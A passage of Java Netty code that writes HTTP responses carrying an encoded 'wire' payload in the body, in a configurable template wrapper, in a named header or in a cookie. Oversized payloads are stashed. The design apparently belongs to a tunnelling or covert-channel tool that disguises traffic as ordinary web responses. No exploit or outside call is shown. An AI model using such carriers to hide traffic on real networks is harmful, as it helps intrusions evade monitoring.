        if (body != null && ("header".equalsIgnoreCase(responseCarrier) || "cookie".equalsIgnoreCase(responseCarrier))) {
            if (body.length > 4096) {
                status = 500;
                value = new byte[0];
            } else {
                responseHeaderValue = new String(body, java.nio.charset.Charset.forName("UTF-8"));
                value = new byte[0];
            }
        }
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(value));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, body == null ? "application/octet-stream" : cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, value.length);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        if (responseHeaderValue != null) {
            if ("header".equalsIgnoreCase(responseCarrier)) response.headers().set(cfgRespCarrierField(), responseHeaderValue);
            else response.headers().set(HttpHeaderNames.SET_COOKIE, cfgRespCarrierField() + "=" + responseHeaderValue + "; Path=/; HttpOnly");
        }
        flushNettyResponse(ctx, response);
    }
    protected byte[] encodeNettyResponseRaw(byte[] wire, HttpRequest request) {
        return encodeConfiguredPayload(wire, null);
    }
    protected byte[] encodeNettyResponseTemplate(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
        byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        return body;
    }
    protected byte[] encodeNettyResponseHeader(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashNettyResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        return encoded;
    }
    protected byte[] encodeNettyResponseCookie(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashNettyResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        return encoded;
    }
    protected void writeNettyResponseRaw(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        writeNettyResponseBody(ctx, status, body);
    }
    protected void writeNettyResponseTemplate(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        writeNettyResponseBody(ctx, status, body);
    }
    protected void writeNettyResponseHeader(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        if (body == null) {
            writeNettyResponseBody(ctx, status, null);
            return;
        }
        if (body != null && body.length > 4096) {
            writeNettyResponseBody(ctx, 500, null);
            return;
        }
        writeNettyResponseHeaderBody(ctx, status, new String(body == null ? new byte[0] : body, java.nio.charset.Charset.forName("UTF-8")));
    }
    protected void writeNettyResponseCookie(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        if (body == null) {
            writeNettyResponseBody(ctx, status, null);
            return;
        }
        if (body != null && body.length > 4096) {
            writeNettyResponseBody(ctx, 500, null);
            return;
        }
        writeNettyResponseCookieBody(ctx, status, new String(body == null ? new byte[0] : body, java.nio.charset.Charset.forName("UTF-8")));
    }
    private void writeNettyResponseBody(ChannelHandlerContext ctx, int status, byte[] body) {
        byte[] value = body == null ? new byte[0] : body;
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(value));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, value.length);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        flushNettyResponse(ctx, response);
    }
    private void writeNettyResponseHeaderBody(ChannelHandlerContext ctx, int status, String value) {
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(new byte[0]));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, 0);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        response.headers().set(cfgRespCarrierField(), value);
        flushNettyResponse(ctx, response);
    }
    private void writeNettyResponseCookieBody(ChannelHandlerContext ctx, int status, String value) {
        FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, HttpResponseStatus.valueOf(status), Unpooled.wrappedBuffer(new byte[0]));
        response.headers().set(HttpHeaderNames.CONTENT_TYPE, cfgRespContentType());
        response.headers().setInt(HttpHeaderNames.CONTENT_LENGTH, 0);
        if (!cfgRespHasCacheControl()) response.headers().set(HttpHeaderNames.CACHE_CONTROL, "no-store");
        String[] headers = cfgRespHeaders();
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) response.headers().set(headers[i], headers[i + 1]);
        response.headers().set(HttpHeaderNames.SET_COOKIE, cfgRespCarrierField() + "=" + value + "; Path=/; HttpOnly");
        flushNettyResponse(ctx, response);
    }
    private static void flushNettyResponse(ChannelHandlerContext ctx, FullHttpResponse response) {
        ctx.writeAndFlush(response);
        if (!ctx.channel().config().isAutoRead()) ctx.read();
    }
    protected static byte[] decodeHex(String hex, int expected) {
        if (hex == null || hex.length() != expected * 2) {
            throw new IllegalArgumentException("invalid hexadecimal value length");
        }
        byte[] value = new byte[expected];
        for (int i = 0; i < expected; i++) {
            int hi = Character.digit(hex.charAt(i * 2), 16);
            int lo = Character.digit(hex.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                throw new IllegalArgumentException("invalid hexadecimal character");
            }
            value[i] = (byte) ((hi << 4) | lo);
        }
        return value;
    }
}
